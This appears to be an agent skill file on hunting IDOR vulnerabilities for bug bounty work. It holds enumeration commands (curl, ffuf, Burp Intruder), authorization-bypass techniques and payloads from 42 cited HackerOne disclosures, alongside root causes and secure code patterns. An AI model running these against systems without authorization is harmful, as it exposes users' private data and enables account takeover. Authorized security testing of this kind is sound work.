---
name: hunt-idor
description: Hunting skill for IDOR vulnerabilities. UUID enumeration, sequential IDs, GraphQL IDOR, multi-tenant data access, mass assignment chaining, and parameter-based object reference bypass. Use when hunting idor on any target.
sources: github, hackerone_public
---

## Crown Jewel Targets

**Why IDOR pays big:**
- Direct access to other users' data without authentication bypass — clear, demonstrable impact
- Chains easily with privilege escalation, financial fraud, and account takeover
- Affects virtually every application with user-owned resources

**Highest-value asset types (by payout potential):**

| Asset Type | Why It Pays |
|---|---|
| Financial documents / billing APIs | PII + financial data exposure (Shopify, Uber, PayPal) |
| Private repositories / source code | IP theft, critical data loss (GitHub) |
| User messages / DMs | Privacy violation at scale (Reddit) |
| Account management endpoints | User addition, deletion, privilege escalation (PayPal, Mozilla) |
| Business/org administration | Cross-tenant escalation, employee PII (Uber) |
| Content moderation/admin actions | Operational sabotage (Reddit mod logs) |

**Programs that pay most for IDOR:**
- Platforms with multi-tenancy (SaaS, B2B tools)
- Fintech and payment processors
- Social platforms with private content
- Developer tools with org/repo isolation

---

## Attack Surface Signals

**URL patterns that scream IDOR:**
```
/api/v1/users/{id}/
/api/v*/orders/{order_id}
/invoices/download?id=
/reports/{uuid}/
/messages/{thread_id}
/admin/orgs/{org_id}/members
/migration/{migration_id}/files
/graphql (query params with IDs)
/api/business/{business_id}/
/vouchers/{voucher_id}/policy
```

**Response header signals:**
- `Content-Type: application/json` on endpoints accepting raw IDs
- No `X-Frame-Options` or CORS misconfigs paired with ID params
- `Authorization: Bearer` tokens that are user-scoped but hit org-level resources

**JavaScript source patterns:**
```javascript
// Look for hardcoded or interpolated IDs in JS
fetch(`/api/v1/users/${userId}/profile`)
axios.get('/invoices/' + invoiceId)
graphql query { billingDocument(id: $docId) }
// Redux/state stores exposing foreign IDs
state.currentUser.organizationId
```

**Tech stack signals:**
- GraphQL endpoints (query-based IDORs are often missed)
- REST APIs with sequential integer IDs (most vulnerable)
- UUIDs that are predictable or leaked in other responses
- Multi-tenant SaaS apps with `org_id`, `account_id`, `business_id` params
- Mobile apps (Burp the APK — mobile APIs often skip authorization checks)

---

## Step-by-Step Hunting Methodology

1. **Map all object references in the application**
   - Browse every feature authenticated as User A
   - Capture all requests in Burp Suite
   - Filter for requests containing: `id=`, `_id=`, `uuid=`, `/v1/{noun}/{id}`, query params with numeric/UUID values

2. **Enumerate ID types**
   - Sequential integers → enumerate ±1, ±100
   - UUIDs → check if they appear in other responses or JS files
   - Hashed IDs → check if leaked in public endpoints, metadata, or GraphQL introspection

3. **Create two separate accounts (same privilege level)**
   - User A: resource owner
   - User B: attacker account
   - Log all IDs belonging to User A while authenticated as User A

4. **Replay User A's resource IDs as User B**
   - Replace session cookie/token with User B's credentials
   - Send identical requests referencing User A's object IDs
   - Test ALL HTTP verbs: GET, POST, PUT, PATCH, DELETE on each endpoint

5. **Test cross-tenant/cross-org scenarios**
   - Create accounts in separate organizations/businesses
   - Test if Org B's session can reference Org A's IDs
   - Pay special attention to admin/management endpoints

6. **Test GraphQL specifically**
   - Run introspection: `{ __schema { queryType { fields { name } } } }`
   - For every query/mutation taking an `id` argument, substitute another user's ID
   - Test both queries (read) and mutations (write/delete)

7. **Test write/destructive operations, not just reads**
   - Can User B DELETE User A's resources?
   - Can User B MODIFY User A's content?
   - Can User B ADD themselves to User A's account?

8. **Chain IDORs together**
   - Use one IDOR's leaked data (org IDs, user IDs) to fuel the next
   - IDOR → leaked ID → second IDOR → privilege escalation

9. **Test state-changing edge cases**
   - Expired tokens/invites that can still be accepted
   - Race conditions on resource IDs
   - Indirect references: `?sort=id` or `?filter[user_id]=`

10. **Document the exact differential**
    - Confirm User B has NO legitimate access to User A's resource
    - Screenshot/log the 200 OK vs expected 403/404

---

## Payload & Detection Patterns

**Basic IDOR test with curl (swap cookie/token):**
```bash
# Get User A's resource ID while authenticated as A
curl -s -H "Cookie: session=USER_A_SESSION" \
  https://target.com/api/v1/invoices/12345

# Replay with User B's session
curl -s -H "Cookie: session=USER_B_SESSION" \
  https://target.com/api/v1/invoices/12345

# Success = 200 OK with User A's data
```

**GraphQL IDOR test:**
```bash
curl -s -X POST https://target.com/graphql \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ billingDocument(id: \"USER_A_DOC_ID\") { id amount pdfUrl } }"}'
```

**Enumerate sequential IDs with ffuf:**
```bash
ffuf -u "https://target.com/api/v1/orders/FUZZ" \
  -w ids.txt \
  -H "Authorization: Bearer USER_B_TOKEN" \
  -mc 200 \
  -o idor_results.json
```

**Generate sequential ID wordlist:**
```python
# Generate IDs around a known value
known_id = 48291
with open("ids.txt", "w") as f:
    for i in range(known_id - 500, known_id + 500):
        f.write(str(i) + "\n")
```

**Burp Intruder payload for IDOR scanning:**
```
GET /api/messages/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer USER_B_TOKEN

# Mark §12345§ as injection point
# Use numeric sequential payload: 12000-13000
# Filter responses by length difference or status 200
```

**JavaScript scraping for leaked IDs:**
```bash
# Find IDs in JS bundles
curl -s https://target.com/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u

# Find object references in API responses
curl -s -H "Cookie: session=USER_A" \
  https://target.com/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
```

**Grep patterns for source code review:**
```bash
# Missing authorization checks in common frameworks
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "params\[:id\]\|params\['id'\]" --include="*.rb" .
grep -r "request\.args\.get\('id'\)" --include="*.py" .

# Look for direct ORM queries without user scoping
grep -r "Model\.find(params" --include="*.js" .
# vs secure pattern: Model.find({ id: params.id, userId: req.user.id })
```

**IDOR via HTTP method tampering:**
```bash
# Try undocumented methods
for method in GET POST PUT PATCH DELETE OPTIONS HEAD; do
  echo "=== $method ==="
  curl -s -X $method \
    -H "Authorization: Bearer USER_B_TOKEN" \
    https://target.com/api/v1/users/USER_A_ID/profile
done
```

---

## Common Root Causes

1. **Missing ownership check in ORM queries**
   ```javascript
   // VULNERABLE: fetches any record
   const invoice = await Invoice.findById(req.params.id);
   
   // SECURE: scopes to authenticated user
   const invoice = await Invoice.findOne({ _id: req.params.id, userId: req.user.id });
   ```

2. **Authorization at the route level, not object level**
   - Developer checks "is user logged in?" but not "does this user own this object?"
   - Middleware confirms authentication; individual handlers skip ownership validation

3. **Trusting client-supplied IDs in request bodies**
   - Mobile apps or SPAs send `org_id` in POST body; server uses it directly without verifying caller belongs to that org

4. **GraphQL resolvers without field-level authorization**
   - Query resolvers fetch by ID from database without checking if the requesting user has permission
   - Especially common when resolvers are auto-generated from schema

5. **Inconsistent authorization across HTTP verbs**
   - GET endpoint is protected; POST/DELETE on same resource path is not
   - Common in APIs built incrementally by different developers

6. **Indirect references exposed via related objects**
   - Object A (accessible) contains a reference to Object B (should be private)
   - Developer only protects direct access to B, not indirect references through A

7. **Race conditions and state-based IDORs**
   - Authorization checked at creation time, not at access time
   - Invites/tokens remain valid after the granting permission is revoked

8. **Multi-tenant isolation failures**
   - Developers implement per-user access control but forget cross-org boundaries
   - `user_id` check present; `org_id` / `tenant_id` check absent

---

## Bypass Techniques

### UUIDs instead of sequential integers
**Bypass:** UUIDs often leak in other API responses, notification emails, webhooks, GraphQL queries, or JS source
**Technique:** Harvest UUIDs from accessible endpoints, then replay against restricted ones

### Indirect/hashed object references
**Bypass:** Decode the hash (often base64 or simple obfuscation), or find the original ID in another response
**Technique:** `echo "dXNlcl8xMjM0NQ==" | base64 -d` → `user_12345`

### Short-lived tokens per resource
**Bypass:** Tokens sometimes reusable across users if server only validates token format, not binding
**Technique:** Use your own token to access another user's resource ID

### Rate limiting on enumeration
**Bypass:** Slow enumeration (1 req/5s), use distributed IPs, or exploit non-enumeration IDORs (you already know the target's ID from another leak)

### Checking `user_id` in WHERE clause
**Bypass:** Check if the same endpoint exists at a different API version (`/v1/` vs `/v2/`) — authorization logic is often version-specific
**Technique:** Check JS bundles for older API version calls

### CORS restrictions
**Bypass:** IDOR doesn't require cross-origin exploitation — you're testing API endpoints directly with your own session

### "Opaque" references via server-side sessions
**Bypass:** Look for any endpoint that *returns* the internal ID, then use it elsewhere; APIs often expose IDs in `Location` headers, error messages, or metadata

### Parameter filtering/WAF on common patterns
**Bypass:** Try nested JSON `{"data": {"id": "VICTIM_ID"}}`, HTTP parameter pollution `?id=own_id&id=victim_id`, or parameter name variations `user_id`, `userId`, `uid`, `account`

### No ID parameter in request
**Bypass:** Add ID parameters to endpoints that don't expect them. Some APIs default to the current user's data when no ID is supplied but honor an explicit ID when present. Try `GET /api/pictures` → `GET /api/pictures?user_id=victim_id`. Mine parameter names from other endpoints (delete, edit) and from Burp history.

### REST extension filtering
**Bypass:** Append `.json` or `.xml` to the endpoint path. Some Ruby/Rails frameworks serve the same resource at distinct routes with inconsistent authorization. Try `GET /user_data/2341` → `GET /user_data/2341.json`.

### Current API version only
**Bypass:** Test outdated API versions where authorization was not yet implemented. Try `POST /v2/GetData` → `POST /v1/GetData`. Versioned APIs often accumulate authorization gaps because older routes are forgotten after migration.

### Scalar ID type enforced
**Bypass:** Wrap the ID in a data type the parser handles differently. Array wrap: `{"id":111}` → `{"id":[111]}`. JSON object wrap: `{"id":111}` → `{"id":{"id":111}}`. Some frameworks coerce array/object inputs back to the scalar and skip the authorization check on the inner value.

### Case-sensitive path matching
**Bypass:** Try case variations on the path, especially for admin/management endpoints. Example: `GET /admin/profile` → `GET /ADMIN/profile` or `GET /Admin/Profile`. Web frameworks sometimes treat paths case-insensitively while the authorization middleware uses case-sensitive matching (MFLAC pattern).

### UUID-only endpoints
**Bypass:** Swap UUID parameters with numeric IDs. The same object may be referenceable by both a UUID (primary key) and an auto-increment integer (legacy ID or internal FK). Try `GET /file?id=90ri2-xozifke-29ikedaw0d` → `GET /file?id=302`.

### Single content type expected
**Bypass:** Change the `Content-Type` header to bypass authorization implemented inconsistently across parsers. Try switching between `application/json`, `application/xml`, `text/xml`, `text/x-json`, and `application/x-www-form-urlencoded`. The server may authorize one parser but not another.

### Exact object ID string match
**Bypass:** Try wildcard and special characters instead of a valid ID. Examples: `*`, `%`, `_`, `.`, `--`. Some API frameworks interpret these as "all records" or "first record" in certain configurations.

### Default parameter name enforced
**Bypass:** Replace parameter names with alternatives that the backend resolves differently. Example: `GET /api/albums?album_id=123` → `GET /api/albums?account_id=123`. Compare edit vs. view endpoints or use Paramalyzer to find alternative parameter names.

---

## Gate 0 Validation

Before writing the report, answer all three:

1. **What can the attacker DO right now?**
   Be specific: "Attacker with a valid account can send a GET request to `/api/v1/invoices/{victim_invoice_id}` and receive the victim's full billing document including name, address, and payment amount — without any relationship to that account."

2. **What does the victim LOSE?**
   Map to CIA triad: confidentiality (data exposed), integrity (data modified), or availability (data deleted). "Victim loses confidentiality of private financial records" or "Victim's content is deleted by a third party" — vague answers fail.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Two fresh accounts created ✓
   - Exact HTTP request documented with victim's ID ✓
   - 200 OK response showing victim's data (or confirmed state change) ✓
   - No reliance on pre-existing state or timing ✓
   
   If you can't demo it reproducibly, do not file the report.

---

## Real Impact Examples

**Scenario 1: Financial Data Exposure + Cross-Account Billing Fraud (Uber-style)**
An attacker discovers two related IDORs: one allows reading any organization's voucher policy configuration (exposing org IDs, employee email lists, and payment methods), and a second allows modifying voucher policies using those leaked IDs. Chained together, this enables the attacker to redirect charges to an arbitrary business account, expose employee PII across organizations, and take over invitation links — all without any elevated privileges beyond a basic user account. Impact: financial fraud + mass PII exposure across the B2B platform.

**Scenario 2: Private Repository Read via IDOR on Migration Endpoint (GitHub-style)**
A migration feature allows users to upload files to a migration job. The `migration_id` parameter is not validated against the authenticated user's ownership. An attacker creates their own migration, observes the ID format, and substitutes another user's private migration ID — gaining read access to source code files from private repositories they have no access to. Impact: complete confidentiality bypass for private intellectual property.

**Scenario 3: Account Takeover Chain via Message IDOR (Reddit-style)**
An attacker accesses another user's private message threads by substituting their `thread_id` in a messaging API endpoint. The response includes message content, metadata, and — critically — session or verification tokens sent via internal messages. The attacker leverages the token found in the messages to perform account recovery steps, escalating a read-only IDOR into full account takeover. Impact: complete account compromise of targeted users at scale.

---

## Disclosed Report Citations

The following real, verified HackerOne IDOR disclosures extend this skill with **modern** (2015-2026) examples across every IDOR subclass in this skill — direct ID substitution, GraphQL `id:` traversal, cookie/parameter swaps, unauthenticated fallback paths, and IDOR→ATO chains. Each entry preserves the actual report (subclass, concrete swapped object, and the missing authorization check) so you can match the vector to the precise gap in your target.

1. **Department of Defense (DoD) — file download id (increment/decrement the [id] param in PDF endpoint, victim PHI attached to 302 redirect body)** (H1 #1085782 · [https://hackerone.com/reports/1085782](https://hackerone.com/reports/1085782))
    - Subclass: file download id (increment/decrement the [id] param in PDF endpoint, victim PHI attached to 302 redirect body)
    - Payload: incrementing the numeric id parameter by 1 (decremented off the ██████ value already used for my daughter's record in https://████=[id])
    - Root cause: no authorization check verifying the requester is the █████ of the ███████ whose shot-record PDF is served
    - Year: 2021

2. **Department of Defense (DoD) — sequential numeric id swap (Push Server / filepush ftp <ID>)** (H1 #228383 · [https://hackerone.com/reports/228383](https://hackerone.com/reports/228383))
    - Subclass: sequential numeric id swap (Push Server / filepush ftp <ID>)
    - Payload: trailing <ID> in /████/filepush/ftp/303/ (e.g. 303, or 1) swapped to any server id
    - Root cause: application does not validate that the Push Server (id) belongs to the authenticated user's account before showing/editing FTP credentials
    - Year: 2017

3. **Department of Defense (DoD) — IDOR to email change -> ATO** (H1 #969223 · [https://hackerone.com/reports/969223](https://hackerone.com/reports/969223))
    - Subclass: IDOR to email change -> ATO
    - Payload: the ID parameter on the account update POST changed to the victim's id (e.g. id=1)
    - Root cause: profile update endpoint does not restrict POST actions to the requester's own account ID and does not require the old password to change the origin email
    - Year: 2020

4. **Department of Defense (DoD) — member id enumeration (RequesteeId) leaking members PII via connection-request + profile endpoints** (H1 #847185 · [https://hackerone.com/reports/847185](https://hackerone.com/reports/847185))
    - Subclass: member id enumeration (RequesteeId) leaking members PII via connection-request + profile endpoints
    - Payload: RequesteeId=████████ in POST /██████ set to arbitrary member user-ids (and cookie UserName) to view member personal info
    - Root cause: no authorization check requiring a relationship/permission before accessing member profile info; any signed-up user can target any member id
    - Year: 2020

5. **HackerOne — GraphQL/array id traversal (hackathon filter dates)** (H1 #663431 · [https://hackerone.com/reports/663431](https://hackerone.com/reports/663431))
    - Subclass: GraphQL/array id traversal (hackathon filter dates)
    - Payload: hackathons[]=28 in /bugs?subject=security&hackathons[]=<id> set to any private hackathon id
    - Root cause: no check that the provided hackathon id is associated with / accessible to the requesting program member
    - Year: 2019

6. **Department of Defense (DoD) — cookie user-id swap** (H1 #1004745 · [https://hackerone.com/reports/1004745](https://hackerone.com/reports/1004745))
    - Subclass: cookie user-id swap
    - Payload: UID2 cookie value changed from 4820038 to 4820036 on My Profile request
    - Root cause: no server-side check that the account associated with the UID2 cookie matches the user-id being loaded
    - Year: 2020

7. **Department of Defense (DoD) — organization UUID + API-UUID swap (view/delete/create private api_keys)** (H1 #1628012 · [https://hackerone.com/reports/1628012](https://hackerone.com/reports/1628012))
    - Subclass: organization UUID + API-UUID swap (view/delete/create private api_keys)
    - Payload: /org/ORG-UUID/apiKeys and /org/ORG-UUID/apiKeys/API-UUID with victim org UUID + API-UUID
    - Root cause: missing authorization: a Member-role user can read/delete/create api_keys for an org (UUID) they should not manage; object-level ownership is not enforced
    - Year: 2022

8. **HackerOne — hacker_username param swap (create public/private feedback for any hacker)** (H1 #262661 · [https://hackerone.com/reports/262661](https://hackerone.com/reports/262661))
    - Subclass: hacker_username param swap (create public/private feedback for any hacker)
    - Payload: hacker_username changed from jong_jong to japzdivino in POST /hacker_reviews
    - Root cause: no check that the reviewed hacker_username matches the report submitter / authorized program; arbitrary usernames accepted
    - Year: 2017

9. **Yelp — locid param swap (view other account's profile locations)** (H1 #966949 · [https://hackerone.com/reports/966949](https://hackerone.com/reports/966949))
    - Subclass: locid param swap (view other account's profile locations)
    - Payload: locid=/profile_location add_or_edit?nonce=<nonce>&locid=<locid> replaced with victim locids wPhD_XkXv2z4Njqekn-sfg, yqLLfgos2xWB-Y9miJ8YcQ
    - Root cause: no server-side control validating the requested locid location belongs to user A before returning it (security-by-obscurity hash only)
    - Year: 2020

10. **Judge.me — comment_id swap (leak buyer info + curate foreign comments)** (H1 #1410498 · [https://hackerone.com/reports/1410498](https://hackerone.com/reports/1410498))
    - Subclass: comment_id swap (leak buyer info + curate foreign comments)
    - Payload: comment_id changed from 1 to arbitrary id in POST /extensions/checkout_comments/curate_comment?comment_id=<id>&curated=ok
    - Root cause: no object-level authorization on comment_id: any shop can read any comment/buyer email and curate comments not theirs
    - Year: 2021

11. **Vimeo — comment_id swap (read private comments on any video)** (H1 #52181 · [https://hackerone.com/reports/52181](https://hackerone.com/reports/52181))
    - Subclass: comment_id swap (read private comments on any video)
    - Payload: GET /122303200?comment_id=13011164 (ID changed to the target private comment id, is_sticky=0&action=comment_edit_form)
    - Root cause: comment_edit_form endpoint does not verify comment_id belongs to a video the requester can view, leaking private comments
    - Year: 2015

12. **Trint — GraphQL node/id traversal (updateProject mutation on victim projectId)** (H1 #587687 · [https://hackerone.com/reports/587687](https://hackerone.com/reports/587687))
    - Subclass: GraphQL node/id traversal (updateProject mutation on victim projectId)
    - Payload: mutation updateProject variables:userId=5c0502a21e1caf750d6c7f59, projectId=i2lu5qZVTwW5UQIhPp_8Ig (victim's)
    - Root cause: updateProject GraphQL mutation doesn't verify the projectId belongs to the requesting userId before renaming
    - Year: 2019

13. **Rocket.Chat — message id swap (deleting messages after leaving/being banned)** (H1 #2028450 · [https://hackerone.com/reports/2028450](https://hackerone.com/reports/2028450))
    - Subclass: message id swap (deleting messages after leaving/being banned)
    - Payload: message id CZZqd6rMVqJoe3mmQCa7aH (captured pre-leave) reused in POST /api/v1/method.call/deleteMessage
    - Root cause: the deleteMessage API only trusts the client-supplied message id and doesn't re-check channel membership/permissions after leaving
    - Year: 2023

14. **Shopify — numeric id swap (expire other user's sessions)** (H1 #56511 · [https://hackerone.com/reports/56511](https://hackerone.com/reports/56511))
    - Subclass: numeric id swap (expire other user's sessions)
    - Payload: id in /admin/settings/account/expire_specific_users_sessions/ DISCARD changed from 7641433 to the victim's id (PATCH)
    - Root cause: no ownership check that the account id in the expire-users-sessions path belongs to the requesting user
    - Year: 2015

15. **Topcoder (lab45) — discardDraftId parameter swap (delete other user's drafts)** (H1 #868590 · [https://hackerone.com/reports/868590](https://hackerone.com/reports/868590))
    - Subclass: discardDraftId parameter swap (delete other user's drafts)
    - Payload: GET /forum/wiki/users/viewmydrafts.action?discardDraftId=<DRAFT_ID> set to any other user's draft id
    - Root cause: there is no check that the draft being discarded belongs to the authenticated user
    - Year: 2020

16. **Department of Defense (DoD) — unauth numeric UID swap -> mass account takeover (chkUser.aspx email change)** (H1 #685338 · [https://hackerone.com/reports/685338](https://hackerone.com/reports/685338))
    - Subclass: unauth numeric UID swap -> mass account takeover (chkUser.aspx email change)
    - Payload: POST /pentester.edu/chkUser.aspx with UID=[YOUR_ID_HERE] changed to a victim's numeric id (e.g. 320573 vs 320572) to reset their email
    - Root cause: chkUser.aspx endpoint performs no authentication / authorization on the numeric UID, allowing anyone to change any account's email
    - Year: 2019

17. **X (MoPub) — order id swap in stats query (order statistics leak)** (H1 #544329 · [https://hackerone.com/reports/544329](https://hackerone.com/reports/544329))
    - Subclass: order id swap in stats query (order statistics leak)
    - Payload: orderKeys:["43b29d60a0944fa9abbdc800044002d6"] in POST /web-client/api/orders/stats/query changed to another user's order key
    - Root cause: the orders/stats endpoint doesn't verify orderKeys belong to the requesting account
    - Year: 2019

18. **Department of Defense (DoD) — numeric user-id in URL path swap (Contact-Info PII leak)** (H1 #2586641 · [https://hackerone.com/reports/2586641](https://hackerone.com/reports/2586641))
    - Subclass: numeric user-id in URL path swap (Contact-Info PII leak)
    - Payload: /5JOINOnline/Board/?ContactCard/<user-id>/1021/1614/false user-id changed from 1328 (User-A) to 1327 (User-B)
    - Root cause: the ContactCard/QuestionCard endpoints lack server-side authorization mapping the requested user-id to the logged-in account
    - Year: 2024

19. **Topcoder (lab45) — uid parameter swap (leak PII of any user via forum observe API)** (H1 #1073420 · [https://hackerone.com/reports/1073420](https://hackerone.com/reports/1073420))
    - Subclass: uid parameter swap (leak PII of any user via forum observe API)
    - Payload: POST /observe/v2/profiles/biome (uid replaced by any user's userID copied from the members profile)
    - Root cause: the observe profiles endpoint doesn't validate uid belongs to the authenticated/profile being viewed, leaking email/name/profile_id
    - Year: 2021

20. **Department of Defense (DoD) — conn-id/username swap (leak the ███████ login authentication username)** (H1 #1093908 · [https://hackerone.com/reports/1093908](https://hackerone.com/reports/1093908))
    - Subclass: conn-id/username swap (leak the ███████ login authentication username)
    - Payload: username / display name value swapped (encoded in request) to the target's ███████ account username
    - Root cause: the endpoint exposes the target username without requiring that the requester is that user; missing authorization/HTTP auth on the directory
    - Year: 2021

21. **Department of Defense (DoD) — sequential numeric id swap (delete any recognized company)** (H1 #1627974 · [https://hackerone.com/reports/1627974](https://hackerone.com/reports/1627974))
    - Subclass: sequential numeric id swap (delete any recognized company)
    - Payload: GET /████/Security/AES/Companies/Delete/71712 where the trailing id 71712 changed to any other company id
    - Root cause: no check that the company being deleted belongs to the authenticated user/vendor account, allowing brute-forced deletion
    - Year: 2022

22. **Veris — terminal/gatekeeper id swap (get authentication details of any gatekeeper)** (H1 #120293 · [https://hackerone.com/reports/120293](https://hackerone.com/reports/120293))
    - Subclass: terminal/gatekeeper id swap (get authentication details of any gatekeeper)
    - Payload: gatekeeper/terminal id value changed to a victim id in the API request
    - Root cause: no authorization check verifying the requesting user is authorized to view that terminal/gatekeeper's authentication details
    - Year: 2016

23. **X (Twitter/Fabric) — Mopub activate organization IDOR (steal API token)** (H1 #95552 · [https://hackerone.com/reports/95552](https://hackerone.com/reports/95552))
    - Subclass: Mopub activate organization IDOR (steal API token)
    - Payload: POST /api/v3/organizations/5460d2394b793294df01104a/mopub/activate (swap organization id to victim org)
    - Root cause: Missing authorization/ownership check on organization id in mopub/activate, leaks organization api_key/build_secret/mopub token of other orgs
    - Year: 2015

24. **Logitech — IDOR on user_id field in store whitelist apply form** (H1 #983070 · [https://hackerone.com/reports/983070](https://hackerone.com/reports/983070))
    - Subclass: IDOR on user_id field in store whitelist apply form
    - Payload: POST /api/v1/store/whitelist with user_id param set to victim's account id (sequential, guessable)
    - Root cause: Missing check that submitted user_id belongs to the authenticated user; lets attacker submit/apply form as other accounts
    - Year: 2020

25. **Acronis — IDOR on lead endpoint leaking private user info** (H1 #1182465 · [https://hackerone.com/reports/1182465](https://hackerone.com/reports/1182465))
    - Subclass: IDOR on lead endpoint leaking private user info
    - Payload: GET /api/v1/lead/id:929-HVV-335&token:_mch-acronis.com-1614775941608-39238 (swap last 5 guessable integer digits of the lead token)
    - Root cause: Missing authorization check; guessable integer token lets attacker enumerate and steal other users' private lead PII
    - Year: 2021

26. **Concrete CMS — Comment enumeration via cnvID (IDOR)** (H1 #265284 · [https://hackerone.com/reports/265284](https://hackerone.com/reports/265284))
    - Subclass: Comment enumeration via cnvID (IDOR)
    - Payload: POST /index.php/tools/required/conversations/view_ajax with incremental cnvID integers
    - Root cause: Missing access/authorization check on cnvID (unauthenticated), lets attacker enumerate comments from all blog posts
    - Year: 2017

27. **Automattic (CrowdSignal) — IDOR move content to another user (content takeover)** (H1 #915127 · [https://hackerone.com/reports/915127](https://hackerone.com/reports/915127))
    - Subclass: IDOR move content to another user (content takeover)
    - Payload: POST /dashboard with actionable[] parameter changed to victim's sequential content ID (used with Move-to-another-user)
    - Root cause: Missing authorization check on actionable[] content ID, lets attacker move/takeover victim's content
    - Year: 2020

28. **HackerOne — IDOR in report CSV export leaks Custom Field Attribute IDs** (H1 #510759 · [https://hackerone.com/reports/510759](https://hackerone.com/reports/510759))
    - Subclass: IDOR in report CSV export leaks Custom Field Attribute IDs
    - Payload: POST /reports/export with report_ids[] including another program's report id e.g. 118
    - Root cause: Missing authorization check that every report_ids[] belongs to the user's accessible programs; leaks other programs' Custom Field attribute IDs
    - Year: 2019

29. **Vimeo — Insecure Direct Object Reference Reset Password** (H1 #42587 · [https://hackerone.com/reports/42587](https://hackerone.com/reports/42587))
    - Subclass: Insecure Direct Object Reference Reset Password
    - Payload: Password reset request for an arbitrary victim account (change the account id in the reset request)
    - Root cause: Missing authorization/ownership binding in the password-reset flow, allows resetting any user's password
    - Year: 2015

30. **Vimeo — IDOR unauthorized access to private Channel videos** (H1 #45960 · [https://hackerone.com/reports/45960](https://hackerone.com/reports/45960))
    - Subclass: IDOR unauthorized access to private Channel videos
    - Payload: GET /tools/widget/montage?widget=1&preview=1&user_id=...&badge_stream=channel&badge_channel=870575&badge_album=... (enumerate badge_channel param)
    - Root cause: Missing authorization check on private channel membership; enumerating badge_channel exposes videos of private channels
    - Year: 2015

31. **Airbnb — IDOR generating unlimited free travel gift invites** (H1 #49499 · [https://hackerone.com/reports/49499](https://hackerone.com/reports/49499))
    - Subclass: IDOR generating unlimited free travel gift invites
    - Payload: GET /c/fun?euid=2&ri=14052213&s=30 (tweak euid and ri to arbitrary numbers)
    - Root cause: Missing validation of euid/ri values, lets attacker generate unlimited valid gift invites and spoof usernames
    - Year: 2015

32. **HackerOne — IDOR delete via CreateOrUpdateHackerCertification GraphQL mutation** (H1 #2122671 · [https://hackerone.com/reports/2122671](https://hackerone.com/reports/2122671))
    - Subclass: IDOR delete via CreateOrUpdateHackerCertification GraphQL mutation
    - Payload: POST /graphql mutation CreateOrUpdateHackerCertification with the ID string changed to another user's certification ID
    - Root cause: Missing authorization check on the certification ID, allows deleting other users' licenses/certifications
    - Year: 2023

33. **Dept of Defense — Authorization bypass / IDOR on admin application endpoint (PII)** (H1 #1489470 · [https://hackerone.com/reports/1489470](https://hackerone.com/reports/1489470))
    - Subclass: Authorization bypass / IDOR on admin application endpoint (PII)
    - Payload: curl the admin endpoint POST with url=%2F... and modifiable application-id param set to target record (up to ~50000)
    - Root cause: Missing authorization check; admin SPA endpoint reachable and returns PII of any application id
    - Year: 2022

34. **MTN Group — IDOR getUserNotes PII leak** (H1 #1773609 · [https://hackerone.com/reports/1773609](https://hackerone.com/reports/1773609))
    - Subclass: IDOR getUserNotes PII leak
    - Payload: POST /app/getUserNotes with JSON {"params":{"updates":[{"param":"user","value":{"userEmail":"<PUT_VICTIM_EMAIL_HERE>"}}]}}
    - Root cause: Missing authorization check that the requester is allowed to fetch notes for the given userEmail, exposing phone/account PII
    - Year: 2022

35. **Veris — Critical IDOR delete any venue of any organization** (H1 #120123 · [https://hackerone.com/reports/120123](https://hackerone.com/reports/120123))
    - Subclass: Critical IDOR delete any venue of any organization
    - Payload: DELETE request on venue endpoint with venue id swapped to a target venue of another organization
    - Root cause: Missing authorization check on venue id, allows remote deletion of any organization's venue
    - Year: 2016

36. **Outpost (Palo Alto) — IDOR note edit + HTML injection any user** (H1 #914331 · [https://hackerone.com/reports/914331](https://hackerone.com/reports/914331))
    - Subclass: IDOR note edit + HTML injection any user
    - Payload: PUT /api/v1/note/b9db186a-c0af-462d-ad71-c30c2bfd7cf5 (swap note uuid to victim's, inject HTML body)
    - Root cause: Missing authorization/role check on note uuid; member role can edit any user's notes
    - Year: 2020

37. **Veris — Critical IDOR delete any member of any organization** (H1 #120115 · [https://hackerone.com/reports/120115](https://hackerone.com/reports/120115))
    - Subclass: Critical IDOR delete any member of any organization
    - Payload: DELETE /api/v1/org-member/4/[MEMBER_ID] (change member id to any other org's member id)
    - Root cause: Missing authorization check on member id, deleting a member of another organization
    - Year: 2016

38. **Reddit — IDOR modify the social/custom links of any user** (H1 #1661113 · [https://hackerone.com/reports/1661113](https://hackerone.com/reports/1661113))
    - Subclass: IDOR modify the social/custom links of any user
    - Payload: POST HTTP/2 to gql.reddit.com: first fetch victim link ids by username, then mutate with the victim's socialLinks id
    - Root cause: Missing authorization check that the socialLinks object id belongs to the authenticated user
    - Year: 2022

39. **Shopify — IDOR on BillingDocumentDownload / BillDetails leaking merchant billing data** (H1 #2207248 · [https://hackerone.com/reports/2207248](https://hackerone.com/reports/2207248))
    - Subclass: IDOR on BillingDocumentDownload / BillDetails leaking merchant billing data
    - Payload: POST /api/shopify GraphQL operation BillDetails with BillingInvoice id swapped to another merchant's invoice id
    - Root cause: Missing authorization check on the BillingInvoice id, leaking billing details of other merchants
    - Year: 2023

40. **HackerOne — IDOR edit team-membership visibility (reveal)/concealed for co-members** (H1 #291721 · [https://hackerone.com/reports/291721](https://hackerone.com/reports/291721))
    - Subclass: IDOR edit team-membership visibility (reveal)/concealed for co-members
    - Payload: POST /graphql mutation UpdateTeamMemberVisibility with the team_member id swapped to a co-admin/co-member's id
    - Root cause: Missing authorization check restricting visibility update to the requesting member only, not other team members
    - Year: 2017

41. **Dept of Defense — IDOR + Account Takeover (unauthenticated) password change** (H1 #1004750 · [https://hackerone.com/reports/1004750](https://hackerone.com/reports/1004750))
    - Subclass: IDOR + Account Takeover (unauthenticated) password change
    - Payload: Replace cookie UID2=4820041 with the victim's user id and set userName to victim email, then set new password
    - Root cause: Missing authorization/authentication check on the UID2 cookie and userName, allows changing any user's password
    - Year: 2020

42. **Automattic (Pressable) — IDOR API applications leaks Client ID/Secret (token, ATO)** (H1 #1695454 · [https://hackerone.com/reports/1695454](https://hackerone.com/reports/1695454))
    - Subclass: IDOR API applications leaks Client ID/Secret (token, ATO)
    - Payload: POST /api/applications with application%5Bid%5D= swapped to victim's app id and only authenticity_token sent also
    - Root cause: Missing authorization check on application id; endpoint returns victim app page exposing Client ID & Client Secret
    - Year: 2022

